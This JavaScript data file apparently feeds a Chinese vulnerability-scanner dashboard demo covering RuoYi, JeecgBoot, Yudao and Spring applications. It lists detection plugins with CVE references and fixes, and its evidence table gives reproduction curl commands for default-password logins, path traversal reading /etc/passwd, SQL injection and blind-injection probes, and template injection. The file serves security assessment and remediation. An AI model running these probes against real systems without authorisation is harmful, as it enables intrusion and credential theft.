/* ============================================================
   数据层：插件 / 模式 / 报告格式均取自项目真实信息；
   任务与发现是演示数据，但所有统计（总览、图表、资产、报告）都从这一份数据派生。
   ============================================================ */

const MODE = {
  u: { name: "综合扫描", desc: "指纹 + 目录 + 漏洞 + 爆破，全流程" },
  m: { name: "目录扫描", desc: "只扫敏感路径与文件泄露" },
  p: { name: "漏洞检测", desc: "只跑 POC 插件，不爆破" },
  l: { name: "登录爆破", desc: "后台与中间件口令爆破" },
};

const STATUS = {
  pending: ["排队中", "var(--amber)"],
  running: ["扫描中", "var(--blue)"],
  done: ["已完成", "var(--green)"],
  failed: ["失败", "var(--red)"],
  cancelled: ["已取消", "var(--text-3)"],
  interrupted: ["已中断", "var(--text-3)"],
};

const PKG = { ruoyi: "若依专项", spring: "Spring 生态", common: "通用 Web", jeecgboot: "JeecgBoot", yudao: "芋道" };
const TYPE = { auth: "口令", rce: "远程代码执行", file_read: "文件读取", sqli: "SQL 注入", ssti: "模板注入", info: "信息泄露", unauth: "未授权", config: "配置不当" };
const FORMATS = ["html", "json", "csv", "pdf", "docx", "xlsx", "sarif"];
const TOTAL_POC = 63;

/* 漏洞库条目（原型列出 30 条，真实项目 63 条） */
const PLUGINS = [
  { name: "后台默认口令（admin/admin123）", sev: "HIGH", pkg: "ruoyi", type: "auth", cve: "", ver: "", waf: true,
    desc: "POST /login 不带验证码尝试登录，响应含 token 或 code:200 即默认口令未修改。验证码场景会显式标记 UNKNOWN。",
    fix: "强制修改 admin 默认口令为高强度密码；启用登录验证码；限制 admin 仅内网访问；登录失败次数阈值锁定。" },
  { name: "Druid 弱口令爆破", sev: "HIGH", pkg: "ruoyi", type: "auth", cve: "", ver: "", waf: true,
    desc: "对 /druid/submitLogin 用 6 个默认用户名 + 字典爆破，命中 success 即成功。",
    fix: "修改 Druid 监控默认口令，限制访问来源 IP，关闭未授权的 /druid 路径。" },
  { name: "任意文件读取", sev: "HIGH", pkg: "ruoyi", type: "file_read", cve: "CNVD-2021-01931", ver: ">=4.0,<4.7", waf: true,
    desc: "通过 /common/download/resource 的 resource 参数目录穿越读取 /etc/passwd。",
    fix: "限制 resource 参数路径，禁止 .. 目录穿越，下载接口强制鉴权。" },
  { name: "任意文件读取（路径穿越）", sev: "HIGH", pkg: "ruoyi", type: "file_read", cve: "CNVD-2021-01931", ver: ">=4.0,<4.7", waf: true,
    desc: "resource 参数未做白名单校验，构造 ../ 路径穿越可读取任意文件。",
    fix: "resource 参数白名单校验（仅允许 /profile/upload/ 下的文件）；升级到若依 4.7+。" },
  { name: "任意文件上传", sev: "HIGH", pkg: "ruoyi", type: "rce", cve: "", ver: ">=3.0", waf: true,
    desc: "/common/upload 未授权可写：上传无害 .txt 探针，响应 JSON 含 url/fileName 字段即存在。",
    fix: "强制 /common/upload 鉴权；服务端白名单校验扩展名；上传目录不可执行。" },
  { name: "定时任务 RCE（未授权访问）", sev: "HIGH", pkg: "ruoyi", type: "rce", cve: "", ver: ">=3.0", waf: true,
    desc: "/monitor/job/edit 接口未授权可访问：攻击者可编辑 invokeTarget 触发 RCE。插件只验证编辑接口未鉴权，不实际修改任务或触发执行。",
    fix: "强制 /monitor/job/** 鉴权；白名单校验 invokeTarget 调用目标，禁止 ruoYiConfig 等敏感方法。" },
  { name: "定时任务任意文件读取", sev: "HIGH", pkg: "ruoyi", type: "file_read", cve: "", ver: ">=4.0,<4.7", waf: true,
    desc: "定时任务模块可被用来读取任意文件（任意文件读取 / RCE 链的前置步骤）。",
    fix: "升级到 4.7.0+；定时任务接口加鉴权与调用目标白名单。" },
  { name: "定时任务调用目标未校验", sev: "HIGH", pkg: "ruoyi", type: "rce", cve: "", ver: ">=3.0,<4.7", waf: false,
    desc: "定时任务 edit 不限制 invokeTarget，可写入任意方法调用。",
    fix: "升级至 RuoYi 4.7.0+（editSave 增加白名单校验）。" },
  { name: "Nacos 控制台默认口令", sev: "HIGH", pkg: "ruoyi", type: "auth", cve: "", ver: "", waf: false,
    desc: "RuoYi-Cloud 的 Nacos 控制台保留默认口令 nacos/nacos，登录后可读取 / 修改全部配置。",
    fix: "立即修改 Nacos 默认口令并启用强密码；控制台仅内网可达；开启 Nacos 鉴权。" },
  { name: "RuoYi-Cloud Nacos 配置泄露", sev: "HIGH", pkg: "ruoyi", type: "info", cve: "CVE-2021-29441", ver: "", waf: false,
    desc: "Nacos 未授权访问可泄露数据库密码、Redis 密码、JWT 密钥等敏感配置。",
    fix: "为 Nacos 控制台添加认证，修改默认密码，限制外网访问 Nacos 端口。" },
  { name: "重置密码页数据权限绕过", sev: "HIGH", pkg: "ruoyi", type: "auth", cve: "CVE-2025-46174", ver: ">=4.0,<=4.8.0", waf: false,
    desc: "GET /system/user/resetPwd/{userId} 缺少数据权限校验，普通用户可越权读取任意用户信息。",
    fix: "升级至 RuoYi 4.8.2+。" },
  { name: "时间盲注（dept）", sev: "HIGH", pkg: "ruoyi", type: "sqli", cve: "CNVD-2021-01931", ver: ">=3.0", waf: false,
    desc: "/system/dept/list 的 params[dataScope] 被拼接进 SQL，通过 if(1=1,sleep(3),0) 是否被服务端求值判定盲注。",
    fix: "对 dataScope 参数做白名单校验，禁止拼接 SQL，使用参数化查询。" },
  { name: "POST 型报错注入（role）", sev: "MED", pkg: "ruoyi", type: "sqli", cve: "", ver: "", waf: false,
    desc: "/system/role/list 的 params[dataScope] 触发 SQL 报错回显。",
    fix: "参数化查询；dataScope 走白名单。" },
  { name: "POST 型报错注入（dept）", sev: "MED", pkg: "ruoyi", type: "sqli", cve: "", ver: "", waf: false,
    desc: "/system/dept/list 的 params[dataScope] 触发 SQL 报错回显。",
    fix: "参数化查询；dataScope 走白名单。" },
  { name: ".env 配置文件泄露", sev: "HIGH", pkg: "common", type: "info", cve: "", ver: "", waf: false,
    desc: "根路径下 .env 可直接下载，常含数据库口令与第三方密钥。",
    fix: "从 Web 根目录移除 .env 或禁止访问；轮换已泄露的凭据。" },
  { name: ".git 源码泄露", sev: "HIGH", pkg: "common", type: "info", cve: "", ver: "", waf: false,
    desc: "/.git/ 可访问，可还原完整源码与提交历史。",
    fix: "禁止 Web 访问 .git 目录；清理发布产物。" },
  { name: "Swagger API 文档泄露", sev: "MED", pkg: "common", type: "info", cve: "", ver: "", waf: false,
    desc: "/swagger-ui.html 或 /v2/api-docs 未鉴权可访问，暴露全部接口与参数。",
    fix: "生产环境关闭 Swagger 或加鉴权。" },
  { name: "CORS 跨域配置不当", sev: "MED", pkg: "common", type: "config", cve: "", ver: "", waf: false,
    desc: "Access-Control-Allow-Origin 反射任意来源且同时允许凭据。",
    fix: "改为白名单来源；避免同时使用 * 与 credentials。" },
  { name: "IDE/SCM 残留文件泄露", sev: "MED", pkg: "common", type: "info", cve: "", ver: "", waf: false,
    desc: ".idea/、.vscode/、.svn/ 等残留目录可访问。",
    fix: "发布前清理 IDE 与 SCM 残留目录。" },
  { name: "shiro_rememberme", sev: "HIGH", pkg: "common", type: "rce", cve: "", ver: "", waf: false,
    desc: "响应含 rememberMe=deleteMe 或使用默认密钥，可构造反序列化 payload。",
    fix: "更换 Shiro 密钥；升级到修复版本。" },
  { name: "Thymeleaf/SpEL 模板注入", sev: "HIGH", pkg: "common", type: "ssti", cve: "", ver: "", waf: false,
    desc: "模板表达式被服务端求值，可注入 __${...}::.x 触发 SpEL 执行。",
    fix: "禁止用户输入进入模板表达式；升级 Thymeleaf。" },
  { name: "MinIO 未授权访问", sev: "MED", pkg: "common", type: "unauth", cve: "", ver: "", waf: false,
    desc: "/minio/health/live 等端点未鉴权，桶策略可能公开。",
    fix: "收紧桶策略；管理端点加鉴权。" },
  { name: "RocketMQ Dashboard 未授权", sev: "MED", pkg: "common", type: "unauth", cve: "", ver: "", waf: false,
    desc: "Dashboard 未登录可访问，可查看集群、topic 与消费组。",
    fix: "为 Dashboard 加认证或限制内网访问。" },
  { name: "Spring Cloud Gateway 远程代码执行", sev: "HIGH", pkg: "spring", type: "rce", cve: "CVE-2022-22947", ver: "", waf: false,
    desc: "Actuator 端点暴露时可通过 SpEL 注入执行代码。",
    fix: "升级 Gateway；关闭 Actuator 外网暴露。" },
  { name: "Spring4Shell 远程代码执行", sev: "HIGH", pkg: "spring", type: "rce", cve: "CVE-2022-22965", ver: "", waf: false,
    desc: "Spring Core 参数绑定导致远程代码执行。",
    fix: "升级 Spring Framework 到 5.3.18+ / 5.2.20+。" },
  { name: "JeecgBoot 报表 SSTI", sev: "HIGH", pkg: "jeecgboot", type: "ssti", cve: "CVE-2022-26809", ver: "", waf: false,
    desc: "JimuReport 模板注入导致远程代码执行。",
    fix: "升级 JimuReport；限制模板变量。" },
  { name: "JeecgBoot 任意文件读取", sev: "HIGH", pkg: "jeecgboot", type: "file_read", cve: "CNVD-2022-39817", ver: "", waf: true,
    desc: "jmreport show 接口 imgUrl 参数可读取任意文件。",
    fix: "升级到修复版本；限制 imgUrl 取值。" },
  { name: "JeecgBoot jmreport SQL 注入", sev: "HIGH", pkg: "jeecgboot", type: "sqli", cve: "CNVD-2022-30348", ver: "", waf: true,
    desc: "jmreport 接口参数未过滤导致 SQL 注入。",
    fix: "升级到修复版本；参数化查询。" },
  { name: "芋道 Druid 监控未授权", sev: "MED", pkg: "yudao", type: "unauth", cve: "", ver: "", waf: false,
    desc: "/druid/ 未鉴权可访问，泄露数据源与 SQL 统计。",
    fix: "为 Druid 配置登录口令。" },
  { name: "芋道 租户未授权", sev: "MED", pkg: "yudao", type: "unauth", cve: "", ver: "", waf: false,
    desc: "租户相关接口未登录可访问。",
    fix: "补齐鉴权。" },
];
const PLUGIN_BY_NAME = Object.fromEntries(PLUGINS.map((p) => [p.name, p]));

/* 判定依据 / 复现命令（命中项的真实形态） */
const EVIDENCE = {
  "后台默认口令（admin/admin123）": ["POST /login  {\"username\":\"admin\",\"password\":\"admin123\"} → 200 {\"code\":200,\"token\":\"eyJhbGciOiJIUzUxMiJ9…\"}", "curl -s -X POST http://TARGET/login -H 'Content-Type: application/json' -d '{\"username\":\"admin\",\"password\":\"admin123\"}'"],
  "Druid 弱口令爆破": ["POST /druid/submitLogin  loginUsername=admin&loginPassword=admin → 302 Location: /druid/index.html", "curl -s -i -X POST http://TARGET/druid/submitLogin -d 'loginUsername=admin&loginPassword=admin'"],
  "任意文件读取": ["GET /common/download/resource?resource=/profile/../../../../../etc/passwd → 200 root:x:0:0:root:/root:/bin/bash", "curl -s 'http://TARGET/common/download/resource?resource=/profile/../../../../../etc/passwd'"],
  "任意文件读取（路径穿越）": ["GET /common/download/resource?resource=../../../../etc/passwd → 200 · Content-Type: application/octet-stream", "curl -s 'http://TARGET/common/download/resource?resource=../../../../etc/passwd'"],
  "任意文件上传": ["POST /common/upload  file=probe.txt → 200 {\"url\":\"/profile/upload/2026/12/05/probe.txt\",\"fileName\":\"probe.txt\"}", "curl -s -F 'file=@probe.txt' http://TARGET/common/upload"],
  "定时任务 RCE（未授权访问）": ["GET /monitor/job/edit → 200（未跳转登录页，接口未鉴权）", "curl -s -i http://TARGET/monitor/job/edit"],
  "定时任务任意文件读取": ["GET /monitor/job/list → 200 · 12 条任务（未鉴权）", "curl -s http://TARGET/monitor/job/list"],
  "Nacos 控制台默认口令": ["POST /nacos/v1/auth/login  username=nacos&password=nacos → 200 {\"accessToken\":\"eyJhbGciOi…\"}", "curl -s -X POST 'http://TARGET/nacos/v1/auth/login' -d 'username=nacos&password=nacos'"],
  "RuoYi-Cloud Nacos 配置泄露": ["GET /nacos/v1/cs/configs?dataId=application-dev.yml&group=DEFAULT_GROUP → 200 · 含 spring.datasource.password", "curl -s 'http://TARGET/nacos/v1/cs/configs?dataId=application-dev.yml&group=DEFAULT_GROUP'"],
  "Swagger API 文档泄露": ["GET /swagger-ui.html → 200 · 142 个接口 · 含 /system/user、/monitor/job", "curl -s http://TARGET/v2/api-docs | head"],
  "CORS 跨域配置不当": ["Origin: https://evil.example → Access-Control-Allow-Origin: https://evil.example · Access-Control-Allow-Credentials: true", "curl -s -I -H 'Origin: https://evil.example' http://TARGET/"],
  "IDE/SCM 残留文件泄露": ["GET /.idea/workspace.xml → 200 · 3.4 KB", "curl -s http://TARGET/.idea/workspace.xml"],
  ".env 配置文件泄露": ["GET /.env → 200 · DB_PASSWORD=***（已脱敏）· REDIS_PASSWORD=***", "curl -s http://TARGET/.env"],
  ".git 源码泄露": ["GET /.git/config → 200 · [remote \"origin\"] url = …", "curl -s http://TARGET/.git/config"],
  "shiro_rememberme": ["GET /login → Set-Cookie: rememberMe=deleteMe · 密钥为默认 ShiroKey", "curl -s -I http://TARGET/login | grep -i rememberme"],
  "POST 型报错注入（role）": ["POST /system/role/list  params[dataScope]=1' → 500 · SQLSyntaxErrorException", "curl -s -X POST http://TARGET/system/role/list -d \"params[dataScope]=1'\""],
  "POST 型报错注入（dept）": ["POST /system/dept/list  params[dataScope]=1' → 500 · SQLSyntaxErrorException", "curl -s -X POST http://TARGET/system/dept/list -d \"params[dataScope]=1'\""],
  "时间盲注（dept）": ["GET /system/dept/list?params[dataScope]=if(1=1,sleep(3),0) → 200 · 耗时 3.02s（基线 0.04s）", "curl -s -o /dev/null -w '%{time_total}' 'http://TARGET/system/dept/list?params[dataScope]=if(1=1,sleep(3),0)'"],
  "Thymeleaf/SpEL 模板注入": ["GET /__${T(java.lang.Runtime).getRuntime()}__::.x → 500 · SpelEvaluationException（表达式被求值）", "curl -s 'http://TARGET/__49__::.x'"],
  "JeecgBoot 报表 SSTI": ["POST /jmreport/testConnection → 500 · 模板表达式被求值", "curl -s -X POST http://TARGET/jmreport/testConnection"],
  "JeecgBoot 任意文件读取": ["GET /jmreport/show?imgUrl=file:///etc/passwd → 200 root:x:0:0:root:/root:/bin/bash", "curl -s 'http://TARGET/jmreport/show?imgUrl=file:///etc/passwd'"],
  "MinIO 未授权访问": ["GET /minio/health/live → 200 · 桶策略 public-read", "curl -s http://TARGET/minio/health/live"],
};
const UNKNOWN_REASON = {
  "定时任务任意文件读取": "接口返回 200，但没有文件内容回显，证据不足",
  "Fastjson 1.2.32": "dnslog 无回显，已重试 2/3",
  "后台默认口令（admin/admin123）": "登录需要验证码，无法自动判定",
  "SnakeYAML 反序列化": "响应超时（>10s），未确认",
};

/* 触发路径 */
const PATH = {
  "后台默认口令（admin/admin123）": "/login", "Druid 弱口令爆破": "/druid/submitLogin",
  "任意文件读取": "/common/download/resource?resource=/profile/../../../../../etc/passwd",
  "任意文件读取（路径穿越）": "/common/download/resource?resource=../../../../etc/passwd",
  "任意文件上传": "/common/upload", "定时任务 RCE（未授权访问）": "/monitor/job/edit",
  "定时任务任意文件读取": "/monitor/job/list", "定时任务调用目标未校验": "/monitor/job/editSave",
  "Nacos 控制台默认口令": "/nacos/v1/auth/login", "RuoYi-Cloud Nacos 配置泄露": "/nacos/v1/cs/configs",
  "重置密码页数据权限绕过": "/system/user/resetPwd/1", "时间盲注（dept）": "/system/dept/list?params[dataScope]=if(1=1,sleep(3),0)",
  "POST 型报错注入（role）": "/system/role/list", "POST 型报错注入（dept）": "/system/dept/list",
  ".env 配置文件泄露": "/.env", ".git 源码泄露": "/.git/config", "Swagger API 文档泄露": "/swagger-ui.html",
  "CORS 跨域配置不当": "/", "IDE/SCM 残留文件泄露": "/.idea/workspace.xml", "shiro_rememberme": "/login",
  "Thymeleaf/SpEL 模板注入": "/__49__::.x", "MinIO 未授权访问": "/minio/health/live",
  "RocketMQ Dashboard 未授权": "/cluster/list.query", "Spring Boot Actuator 未授权": "/actuator",
  "Druid 监控未授权": "/druid/index.html", "H2 Console RCE": "/h2-console", "Jolokia RCE": "/actuator/jolokia",
  "Spring Cloud Config 未授权": "/actuator/env", "Spring4Shell 远程代码执行": "/",
  "RuoYi 代码生成模块 SSTI": "/tool/gen/list", "RuoYi-Plus 定时任务未授权": "/monitor/job/list",
  "JeecgBoot jmreport SQL 注入": "/jmreport/show", "JeecgBoot jmreport 文件上传": "/jmreport/upload",
  "JeecgBoot 字典未授权": "/sys/dict/getDictItems/", "JeecgBoot 默认口令": "/sys/login",
  "JeecgBoot 报表 SSTI": "/jmreport/testConnection", "JeecgBoot 任意文件读取": "/jmreport/show?imgUrl=file:///etc/passwd",
  "芋道 Druid 监控未授权": "/druid/", "芋道 租户未授权": "/system/tenant/list", "Spring Data REST 未授权": "/api",
  "Spring Cloud Gateway 远程代码执行": "/actuator/gateway/routes", "Spring Cloud Function 远程代码执行": "/functionRouter",
  "Heapdump 泄露": "/actuator/heapdump", "Mappings 泄露": "/actuator/mappings", "Trace 泄露": "/actuator/trace",
  "Fastjson 1.2.32": "/api/json", "SnakeYAML 反序列化": "/api/yaml", "K8s API 未授权": "/api/v1/namespaces",
  "Redis 未授权": ":6379", "MongoDB 未授权": ":27017", "Elasticsearch 未授权": "/_cat/indices",
};

const POOL = {
  CONFIRMED: ["后台默认口令（admin/admin123）", "Druid 弱口令爆破", "任意文件读取", "任意文件读取（路径穿越）", "任意文件上传",
    "定时任务 RCE（未授权访问）", "定时任务任意文件读取", "Nacos 控制台默认口令", "RuoYi-Cloud Nacos 配置泄露", "Swagger API 文档泄露",
    "CORS 跨域配置不当", "IDE/SCM 残留文件泄露", ".env 配置文件泄露", ".git 源码泄露", "shiro_rememberme",
    "POST 型报错注入（role）", "POST 型报错注入（dept）", "时间盲注（dept）", "Thymeleaf/SpEL 模板注入", "JeecgBoot 报表 SSTI",
    "JeecgBoot 任意文件读取", "MinIO 未授权访问"],
  SAFE: ["RocketMQ Dashboard 未授权", "Spring Boot Actuator 未授权", "Druid 监控未授权", "H2 Console RCE", "Jolokia RCE",
    "Spring Cloud Config 未授权", "Spring4Shell 远程代码执行", "定时任务调用目标未校验", "重置密码页数据权限绕过", "RuoYi 代码生成模块 SSTI",
    "RuoYi-Plus 定时任务未授权", "JeecgBoot jmreport SQL 注入", "JeecgBoot jmreport 文件上传", "JeecgBoot 字典未授权", "JeecgBoot 默认口令",
    "芋道 Druid 监控未授权", "芋道 租户未授权", "Spring Data REST 未授权", "Spring Cloud Gateway 远程代码执行", "Spring Cloud Function 远程代码执行",
    "Heapdump 泄露", "Mappings 泄露", "Trace 泄露", "Fastjson 1.2.32", "SnakeYAML 反序列化",
    "K8s API 未授权", "Redis 未授权", "MongoDB 未授权", "Elasticsearch 未授权"],
  UNKNOWN: ["定时任务任意文件读取", "Fastjson 1.2.32", "后台默认口令（admin/admin123）", "SnakeYAML 反序列化"],
};

/* 演示任务：8 个目标 / 7 天，统计全部由下面这份数据派生 */
const TASKS = [
  { id: "55270d1c", date: "12-05", start: "17:42:10", target: "http://127.0.0.1:8080", mode: "u", status: "done", dur: 161, c: 22, s: 29, u: 4, cms: "ruoyi", ver: "4.7.8", conf: 0.92, waf: "none" },
  { id: "e387a36f", date: "12-05", start: "17:45:50", target: "http://127.0.0.1:8081", mode: "p", status: "done", dur: 5, c: 0, s: 23, u: 2, cms: "ruoyi", ver: "4.7.8", conf: 0.88, waf: "none" },
  { id: "9e8b3c46", date: "12-04", start: "10:12:03", target: "http://10.0.3.16:8080", mode: "u", status: "done", dur: 243, c: 0, s: 26, u: 2, cms: "ruoyi", ver: "4.6.1", conf: 0.81, waf: "安全狗" },
  { id: "d51f0b7a", date: "12-03", start: "15:30:41", target: "http://10.0.3.15:8080", mode: "p", status: "done", dur: 96, c: 1, s: 19, u: 1, cms: "ruoyi", ver: "4.8.0", conf: 0.9, waf: "none" },
  { id: "a6c2e84b", date: "12-02", start: "09:05:22", target: "http://10.0.3.14:8080", mode: "u", status: "done", dur: 312, c: 7, s: 33, u: 3, cms: "ruoyi", ver: "4.5.0", conf: 0.95, waf: "阿里云 WAF" },
  { id: "3f9a6d05", date: "12-01", start: "11:48:09", target: "http://10.0.3.13:8080", mode: "m", status: "done", dur: 44, c: 0, s: 12, u: 0, cms: "", ver: "", conf: 0.31, waf: "none" },
  { id: "b04e77c1", date: "11-30", start: "14:20:57", target: "http://10.0.3.12:8080", mode: "p", status: "done", dur: 118, c: 3, s: 21, u: 2, cms: "ruoyi", ver: "4.7.1", conf: 0.86, waf: "none" },
  { id: "7c1d9a2e", date: "11-29", start: "16:02:15", target: "http://10.0.3.11:8080", mode: "u", status: "done", dur: 205, c: 0, s: 18, u: 1, cms: "ruoyi", ver: "4.7.8", conf: 0.89, waf: "长亭 SafeLine" },
];

const SCHEDULES = [
  { id: "j1", cron: "0 9 * * *", label: "每天 09:00", target: "http://10.0.3.14:8080", mode: "u", state: "active", last: "今天 09:00", next: "明天 09:00" },
  { id: "j2", cron: "*/30 * * * *", label: "每 30 分钟", target: "http://127.0.0.1:8080", mode: "p", state: "paused", last: "12-04 18:30", next: "已暂停", why: "手动暂停" },
  { id: "j3", cron: "every:600", label: "每 10 分钟", target: "http://10.0.3.16:8080", mode: "m", state: "degraded", last: "12-04 22:10", next: "等待引擎恢复", why: "引擎重启后未恢复" },
];

const WEEK = ["11-29", "11-30", "12-01", "12-02", "12-03", "12-04", "12-05"];
